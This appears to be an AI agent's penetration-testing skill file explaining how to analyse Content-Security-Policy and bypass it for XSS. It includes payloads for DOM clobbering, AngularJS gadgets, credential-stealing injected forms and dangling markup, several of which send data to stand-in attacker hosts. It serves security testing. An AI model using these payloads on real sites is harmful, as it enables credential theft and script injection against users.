---
name: csp-bypass
description: "Analyze Content-Security-Policy and bypass it for XSS using policy injection, allowlisted script gadgets, nonce/strict-dynamic abuses, DOM clobbering, AngularJS CSP mode, form-action abuse, meta refresh, and dangling markup. Use when XSS is blocked or constrained by CSP."
---

# CSP analysis and bypass

CSP is a mitigation, not a fix. First parse the **effective** policy, then find a
sink/gadget the browser still allows. Remember: `default-src` does not cover
`form-action`, `base-uri`, `frame-ancestors`, or `sandbox`; multiple enforced
policies intersect; `Content-Security-Policy-Report-Only` blocks nothing.

Related skills: `xss-finding`, `xss-context-payloads`, `xss-exploitation`,
`xss-header-and-cache`, `client-side-template-injection`.

## 1. Read the policy

Collect all policy sources:

```bash
bctl --session steel network        # response headers (Content-Security-Policy, Link, etc.)
bctl --session steel eval 'JSON.stringify([...document.querySelectorAll("meta[http-equiv]")].map(m=>[m.httpEquiv,m.content]))'
bctl --session steel console        # CSP violation messages, if any
```

For each response, list:

- `Content-Security-Policy` (enforced) and `Content-Security-Policy-Report-Only`
- Multiple CSP headers (must satisfy all enforced policies)
- `script-src-elem`, `script-src`, `default-src`
- Nonces hashes, `strict-dynamic`, `unsafe-inline`, `unsafe-eval`
- Host allowlists (exact, wildcard `*.example.com`, scheme `https:`, `data:`, `blob:`, `*`)
- `base-uri`, `object-src`, `frame-src`, `form-action`, `img-src`, `connect-src`,
  `style-src`, `report-to`, `report-uri`

Effective script rule: `script-src-elem` overrides `script-src` for script
elements; `script-src` falls back to `default-src`. With `strict-dynamic`, modern
browsers ignore host allowlists and unsafe-inline for scripts.

## 2. Bypass strategies

### A. Policy injection (overwrite directives)

If a parameter is reflected into the CSP itself (often `report-uri`), inject a
semicolon and your own directive:

```text
;script-src-elem 'unsafe-inline' 'self'
```

- `report-uri` is usually last; you may need to override existing directives.
- `script-src-elem` can override `script-src` for `<script>` elements in Chrome
  (not event handlers).
- Test whether the reflected value is URL-encoded or sanitized; use semicolon
  and directive names that survive.
- Lab: Reflected XSS protected by CSP, with CSP bypass.

### B. Allowlisted script gadgets

If `script-src` allowlists a host, any file on that host can run. Find:

- JSONP endpoints with a controllable callback
- Old AngularJS / JS libraries on the allowlisted CDN that execute template
  expressions or gadgets from URL/hash
- Hosted user content, renamed/misconfigured assets, or open redirects
- Script gadget datasets (cspbypass.com has 350+ known gadgets)
- Multiple policies: a gadget only works if every enforced policy allows its host
- Caveats: `strict-dynamic` ignores host allowlists; nonces/hashes may gate
  allowed scripts; `unsafe-inline` without nonce/hash/strict-dynamic makes
  inline payloads work directly.

Example: an old AngularJS bundle can be loaded from an allowed origin and a
gadget in URL/hash triggers AngularJS expression execution. (CSP may allow the
script origin while blocking inline scripts.)

### C. Nonce / `strict-dynamic` abuses

- If a nonced script exists and `strict-dynamic` is set, that trusted script can
  load additional scripts. Find a way to make the trusted script load your URL
  via DOM clobbering, HTML injection, or a gadget.
- DOM clobbering example: if page code does
  `script.src = ehy.codeBasePath + '/utils.js'`, inject anchors:

```html
<a id=ehy><a id=ehy name=codeBasePath href=data:,alert(1)//>
```

or an HTTP URL with `?` to absorb the path:

```html
<a id=ehy><a id=ehy name=codeBasePath href="//attacker.example/xss.js?">
```

`script.src` then loads `data:,alert(1)//` or the attacker URL. Requires HTML
injection + a DOM-clobbering gadget + a sink. Use DOM Invader v3 or manual code
review to find clobbered globals.

- If `base-uri` is missing, try injecting `<base href="//attacker.example/">` so
  relative script URLs resolve to your host (only if CSP allows that host).
- Look for nonce reuse/guessable nonces, nonces reflected in DOM, or nonce
  capture via dangling markup.

### D. DOM clobbering

Clobber globals/properties used by trusted script:

- `<img name=getElementById>` or `<form name=querySelector>` shadows
  `document` methods.
- Two elements with the same `id` form an `HTMLCollection`; `x.y` returns the
  element with `name=y`. One anchor can be reconstructed into two by the parser:

```html
<p><a name=y id=x href="javascript:alert(1)">First</p>Second
```

Then `x.y` stringifies to the `href`.

- Use DOM Invader v3's DOM clobbering scan: it records undefined globals the
  page reads and generates markup that clobbers them in hidden frames.

### E. AngularJS CSP mode

AngularJS expressions can bypass CSP that blocks inline scripts/handlers.
In CSP mode use `ng-focus` and `$event.path` (Chrome) with `orderBy`:

```html
<input autofocus ng-focus="$event.path|orderBy:'[].constructor.from([1],alert)'">
```

If length-restricted, use `[1].map(alert)` / `$event.path|orderBy:'[1].map(alert)'`.
See `client-side-template-injection` for the full sandbox escape path.

### F. HTML injection without JavaScript: form-action and meta refresh

Even with `default-src 'none'`, `form-action` does not inherit from
`default-src`. If `form-action` is missing or `'self'`, HTML injection can steal
credentials without JavaScript:

```html
<form>
  <p><label>Username:</label><br><input name=username></p>
  <p><label>Password:</label><br><input type=password name=password></p>
  <textarea name=targetParam><meta name=referrer content=unsafe-url><meta http-equiv=refresh content="5;url=https://COLLABORATOR"></textarea>
  <input type=submit value=submit>
</form>
```

How it works:

1. Form has no `action`, so it submits a GET back to the same page (allowed by
   `form-action 'self'`).
2. The `<textarea>` is named after the reflected parameter; its content is a
   second-stage payload. On submit, username/password/payload enter the query
   string.
3. The page reflects the second-stage payload as real HTML.
   `<meta name=referrer content=unsafe-url>` sends the full URL (including
   credentials) in the `Referer` header; `<meta http-equiv=refresh>` navigates
   to your collector. CSP does not restrict meta refresh navigation and no
   script runs.

If `form-action` allows external URLs, inject a form directly with
`action=https://attacker/` and/or add `formaction=`. Over-eager password managers
may autofill injected password inputs.

### G. Dangling markup (when external script/images blocked)

If full XSS is impossible, capture subsequent HTML data in an attribute that
makes an external request:

```html
"><img src='//attacker.example?
```

The browser reads until the next quote, sending captured markup/data in the URL
(URL-encoded). Other external-request attributes work too. Chrome blocks raw
`<` and newlines in `img` URLs, so try other attributes/tags or user-interaction
variants.

When all external requests are blocked (strict CSP), inject an element that
stores data and sends it on user interaction, e.g. a link/form/button with
`formaction`, or use access keys/popover click triggers. Lab: Reflected XSS
protected by very strict CSP, with dangling markup attack.

### H. Reporting headers as data exfil (no script)

If header injection exists, report-only headers can leak data:

- `Content-Security-Policy-Report-Only: script-src 'none' 'report-sample'; report-to ep`
  leaks the first 40 chars of inline scripts and event handlers.
- `require-trusted-types-for 'script'; script-src 'report-sample' 'unsafe-inline'; report-to ep`
  reports strings passed to DOM sinks at runtime (emails, tokens, account data).
- `Connection-Allowlist-Report-Only: ();report-to=ep` reports every connection
  URL.
- `Report-To` + `NEL` persists a request logger (see `xss-header-and-cache`).

## 3. Common CSP misconfigurations

- `Content-Security-Policy-Report-Only` only reports; it blocks nothing.
- Missing colon: `script-src 'self' https` instead of `https:`.
- Missing semicolon/malformed directive values are ignored.
- Wildcards, `data:`, `blob:`, `unsafe-inline`, `unsafe-eval`, weak/static nonces.
- Allowlisting CDNs with user content or JSONP.
- Forgetting `form-action`, `base-uri`, `object-src`, `frame-ancestors`.
- `default-src` does not cover form-action; multiple policies may interact.

## 4. Verification

Use `bctl` to open the page and inspect console violations/DOM. If a CSP blocks
a payload, check the violation reason; then try a different gadget/vector or
target an allowed directive. Remember to test in the browser that the victim
uses (Chrome vs Firefox vs Safari), since gadgets and parser behavior differ.
